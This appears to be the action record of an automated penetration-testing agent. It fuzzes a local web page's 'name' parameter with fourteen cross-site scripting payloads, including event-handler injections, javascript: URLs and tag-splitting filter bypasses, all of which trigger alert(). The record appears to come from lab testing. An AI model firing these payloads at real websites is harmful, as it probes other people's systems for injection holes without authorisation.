# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":1024,"max-requests":20,"query":{"name":"{{params(p)}}"},"timeout":10,"url":"http://127.0.0.1:32955/page","variables":{"p":["\u003cimg src=x onerror=alert('XSS')\u003e","\u003csvg/onload=alert('XSS')\u003e","\u003cbody onload=alert('XSS')\u003e","\u003c/script\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e","\u003ca href=\"javascript:alert('XSS')\"\u003ex\u003c/a\u003e","\u003ciframe src=javascript:alert('XSS')\u003e","\u003cdetails open ontoggle=alert('XSS')\u003e","\u003cinput autofocus onfocus=alert('XSS')\u003e","\u003cSCRIPT\u003ealert('XSS')\u003c/SCRIPT\u003e","\u003cscript src=x\u003e\u003c/script\u003e","\u003c\u003cscript\u003ealert('XSS')\u003c/script\u003e","\u003cscr\u003cscript\u003eipt\u003ealert('XSS')\u003c/scr\u003c/script\u003eipt\u003e","\u003cimg src=x onerror=alert(1)\u003e","\u003cimg src=x onerror=alert`XSS`\u003e"]}},"identifier":"probe_xss_payloads"}
```

